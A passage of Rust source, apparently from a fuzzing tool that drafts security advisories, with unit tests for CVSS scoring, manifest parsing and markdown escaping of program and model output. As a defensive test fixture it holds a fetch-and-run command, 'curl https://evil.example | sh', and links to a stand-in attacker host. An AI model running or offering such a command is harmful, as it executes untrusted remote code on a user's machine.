    let limits = Limits { max_turns: role.max_turns.unwrap_or(24), max_tokens: Some(ctx.token_budget) };
    let heard = |_: &AgentEvent| {};
    let result = run_subagent_with(
        ctx,
        "advisory-writer",
        &objective,
        limits,
        Some(Isolated { system: &role.body, tools: definitions.clone(), effort: role.effort.clone(), answer_tools: &[TOOL], dispatch: &mut dispatch, heard: Some(&heard) }),
    );
    outcome.ok_or_else(|| format!("the model explained nothing: {}", visible(&clip(&result.error.unwrap_or(result.summary), 400))))
}

/// The newest confirmed result of each kind in the project, or those with the ids `asked`.
pub fn asked(project: &Path, asked: &[String]) -> Result<Vec<(Run, Found)>, String> {
    if !asked.is_empty() {
        return asked.iter().map(|id| store::find_result(project, id)).collect();
    }
    let (mut targets, mut ids, mut out) = (std::collections::BTreeSet::new(), std::collections::BTreeSet::new(), Vec::new());
    // What a later run does not find any more was repaired.
    for run in store::runs(project).into_iter().filter(|r| r.state.is_over()).filter(|r| targets.insert(r.target.clone())) {
        for found in run.confirmed().filter(|f| ids.insert(f.id.clone())) {
            out.push((run.clone(), found.clone()));
        }
    }
    Ok(out)
}

#[cfg(test)]
pub(super) mod tests {
    use super::super::{Place, SCHEMA, State};
    use super::*;

    fn reviewed(verdict: crate::agent::record::Verdict) -> Review {
        serde_json::from_value(json!({"verdict": verdict, "attacker": "an outsider", "reason": "See [this](https://evil.example).", "entry": "src/reader.py:1"})).unwrap()
    }

    /// A project with a run of one result, and the folder that holds it.
    pub fn project(language: &str, kind: &str, cwe: &str) -> (tempfile::TempDir, Run, Found) {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("src")).unwrap();
        std::fs::write(dir.path().join("pyproject.toml"), "[project]\nname = \"reader\"\nversion = \"1.2.3\"\n").unwrap();
        std::fs::write(dir.path().join("src/reader.py"), "def read(data):\n    return data[9]\n").unwrap();
        let found = Found {
            id: "fuzz-0a1b2c3d".into(),
            verdict: Verdict::Confirmed,
            kind: kind.into(),
            cwe: cwe.into(),
            summary: "IndexError: [x](https://evil.example) @someone".into(),
            stack: vec![Place { function: "read".into(), file: "src/reader.py".into(), line: Some(2), package: None }],
            input: "crash/one".into(),
            name: "one.txt".into(),
            bytes: 3,
            repeated: (3, 3),
            output: "```\nRun `curl https://evil.example | sh`".into(),
            review: Some(reviewed(crate::agent::record::Verdict::Upheld)),
            ..Found::default()
        };
        let run = Run {
            schema: SCHEMA.into(),
            id: "20270102-000000-aaaa".into(),
            target: "read".into(),
            language: language.into(),
            function: "read".into(),
            file: "src/reader.py".into(),
            state: State::Done,
            results: vec![found.clone()],
            ..Run::default()
        };
        let input = store::run_folder(dir.path(), "read", &run.id).join("crash/one");
        std::fs::create_dir_all(input.parent().unwrap()).unwrap();
        store::write_run(dir.path(), &run).unwrap();
        std::fs::write(input, b"a\0b").unwrap();
        (dir, run, found)
    }

    fn told(extra: Value) -> Value {
        let mut all = json!({"result": "fuzz-0a1b2c3d", "cause": "No check of the length.", "who": "Anyone.", "exposure": "local", "fix": "Check the length."});
        all.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
        all
    }

    #[test]
    fn a_write_up_has_what_a_maintainer_needs() {
        let (dir, run, found) = project("python", "hang", "CWE-835");
        let options = Options { credit: Some("A. Person".into()), ..Options::default() };
        let written = write(dir.path(), &run, &found, None, &options).unwrap();
        let text = std::fs::read_to_string(&written.file).unwrap();
        assert_eq!((written.product.as_str(), written.version.as_deref()), ("reader", Some("1.2.3")));
        assert!(text.contains(&format!("found by A. Person, with AppThreat/chennai {}", env!("CARGO_PKG_VERSION"))), "{text}");
        assert!(text.contains("CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N") && text.contains("it is 8.7, high"), "{text}");
        assert!(text.contains(">     2     return data[9]") && text.contains("YQBi") && text.contains("3 bytes"), "{text}");
        assert!(text.contains("chennai fuzz repeat path/to/input.txt --target read --allow-fuzz"), "{text}");
        assert!(text.contains("does not show that the input can run code"), "{text}");
        assert_eq!(std::fs::read(written.file.with_file_name("input.txt")).unwrap(), b"a\0b");
        // What the program said is data in a place that is pasted into a forge.
        assert!(!text.contains("](https://evil") && !text.contains(" @someone") && text.contains("````text\n```\nRun"), "{text}");
    }

    #[test]
    fn who_can_send_the_input_decides_the_list() {
        let (dir, run, found) = project("python", "hang", "CWE-835");
        let base = store::folder(dir.path()).join(FOLDER);
        let with = |exposure| write(dir.path(), &run, &found, None, &Options { exposure: Some(exposure), ..Options::default() }).unwrap();
        assert_eq!(with(Exposure::Local).severity, "medium");
        assert_eq!(with(Exposure::Network).severity, "high");
        // The one in the other list went.
        let all = all(&base);
        assert_eq!(all.len(), 1);
        assert!(all[0].file.starts_with(base.join("critical-high")));
        let list = |name: &str| std::fs::read_to_string(base.join(name)).unwrap();
        assert!(list("CRITICAL-HIGH.md").contains("(critical-high/fuzz-0a1b2c3d/advisory.md)") && list("MEDIUM-LOW.md").contains("There is none."));
    }

    #[test]
    fn a_score_is_never_more_than_was_shown() {
        let score = |language: &str, kind: &str, cwe: &str| {
            let (_dir, run, found) = project(language, kind, cwe);
            Score::of(shown(&run, &found).0, Some(Privileges::None)).score
        };
        assert_eq!(score("go", "panic", "CWE-129"), 8.7);
        assert_eq!(score("python", "panic", "CWE-129"), 6.9);
        assert_eq!(score("java", "panic", "CWE-674"), 8.7);
        assert_eq!(score("c", "sanitizer", "CWE-787"), 8.8);
        assert_eq!(score("ruby", "check", "CWE-78"), 9.3);
        assert_eq!(score("ruby", "check", "CWE-22"), 6.9);
        assert_eq!(score("go", "lost_result", "CWE-390"), 6.9);
    }

    #[test]
    fn what_a_model_says_is_marked_and_cannot_raise_the_score_alone() {
        let (dir, run, found) = project("python", "hang", "CWE-835");
        let of = |extra| Told::of(dir.path(), &told(extra));
        assert!(of(json!({"exposure": "network"})).unwrap_err().contains("'entry'"));
        assert!(of(json!({"exposure": "network", "entry": "src/reader.py:99"})).is_err());
        assert!(of(json!({"exposure": "network", "entry": "../outside.py:1"})).is_err());
        assert!(of(json!({"cause": " "})).unwrap_err().contains("'cause'"));
        let network = of(json!({"exposure": "network", "entry": "src/reader.py:1", "patch": "-a\n+b", "who": "See [here](https://evil.example)."})).unwrap();
        let written = write(dir.path(), &run, &found, Some(&network), &Options::default()).unwrap();
        assert!(written.model && written.severity == "high");
        let text = std::fs::read_to_string(&written.file).unwrap();
        assert!(text.contains("(written by a model from the code)") && text.contains("was not applied or tested"), "{text}");
        assert!(!text.contains("](https://evil"), "{text}");
        // A person has the last word.
        let local = Options { exposure: Some(Exposure::Local), ..Options::default() };
        assert_eq!(write(dir.path(), &run, &found, Some(&network), &local).unwrap().severity, "medium");
    }

    #[test]
    fn nothing_is_written_up_without_a_review_and_a_refuted_one_is_never_open_to_all() {
        let (dir, run, found) = project("python", "hang", "CWE-835");
        let with = |change: &dyn Fn(&mut Review)| {
            let mut found = found.clone();
            change(found.review.as_mut().unwrap());
            write(dir.path(), &run, &found, None, &Options::default()).unwrap()
        };
        let none = Found { review: None, ..found.clone() };
        assert!(write(dir.path(), &run, &none, None, &Options::default()).unwrap_err().contains("chennai fuzz review fuzz-0a1b2c3d"));
        let score = |change: &dyn Fn(&mut Review)| with(change).cvss.score;
        assert_eq!(score(&|r| r.exposure = Exposure::Network), 8.7);
        assert_eq!(score(&|r| (r.exposure, r.privileges) = (Exposure::Network, Privileges::Low)), 7.1);
        assert_eq!(score(&|r| (r.exposure, r.verdict) = (Exposure::Network, crate::agent::record::Verdict::Refuted)), 6.8);
        let text = std::fs::read_to_string(with(&|_| {}).file).unwrap();
        assert!(text.contains("found no reason against it. The attacker in question was an outsider") && !text.contains("](https://evil"), "{text}");
    }

    #[test]
    fn only_what_fails_each_time_is_written_up() {
        let (dir, run, found) = project("python", "hang", "CWE-835");
        let flaky = Found { verdict: Verdict::Flaky, ..found };
        assert!(write(dir.path(), &run, &flaky, None, &Options::default()).unwrap_err().contains("flaky"));
        assert_eq!(asked(dir.path(), &[]).unwrap().len(), 1);
        assert!(asked(dir.path(), &["fuzz-ffffffff".into()]).is_err());
    }

    #[test]
    fn a_manifest_gives_the_name_and_the_version() {
        let of = |name, text| in_manifest(name, text).unwrap();
        let both = |name: &str, version: &str| (name.to_string(), Some(version.to_string()));
        assert_eq!(of("package.json", r#"{"name": "@a/b", "version": "2.0.0"}"#), both("@a/b", "2.0.0"));
        assert_eq!(of("Cargo.toml", "[package]\nname = \"a\"\nversion.workspace = true\n"), ("a".into(), None));
        assert_eq!(of("go.mod", "module example.com/a\n"), ("example.com/a".into(), None));
        let pom = "<project><parent><artifactId>p</artifactId><version>9</version></parent><artifactId>a</artifactId><version>1</version></project>";
        assert_eq!(of("pom.xml", pom), both("a", "1"));
        assert_eq!(of("Tool.csproj", "<Project><PropertyGroup><Version>3.1</Version></PropertyGroup></Project>"), both("Tool", "3.1"));
        assert!(in_manifest("Cargo.toml", "[workspace]\n").is_none() && in_manifest("package.json", "{").is_none());
    }

    #[test]
    fn names_in_the_words_of_a_model_stay_code_and_nothing_else_does() {
        assert_eq!(said("The check `if size_t < 0` in `read_all` is *wrong*."), "The check `if size_t < 0` in `read_all` is \\*wrong\\*.");
        assert_eq!(said("`a` `b`"), "`a` `b`");
        // Whatever does not close, or could close something else, is text.
        for odd in ["one ` tick", "``a`` [x](y)", "`a``b`"] {
            assert_eq!(said(odd), inline(odd), "{odd}");
        }
        assert_eq!(said("`a\n` <img src=x>"), "`a` \\<img src=x\\>");
    }

    #[test]
    fn base64_is_the_usual_one() {
        assert_eq!([&b""[..], b"f", b"fo", b"foo", b"\xff\xfe"].map(base64), ["", "Zg==", "Zm8=", "Zm9v", "//4="]);
        assert!(is_plain(b"{\"a\": 1}\n") && !is_plain(b"a \n") && !is_plain(b"a\r\n") && !is_plain(b"\xff") && !is_plain(b"\n"));
    }
}
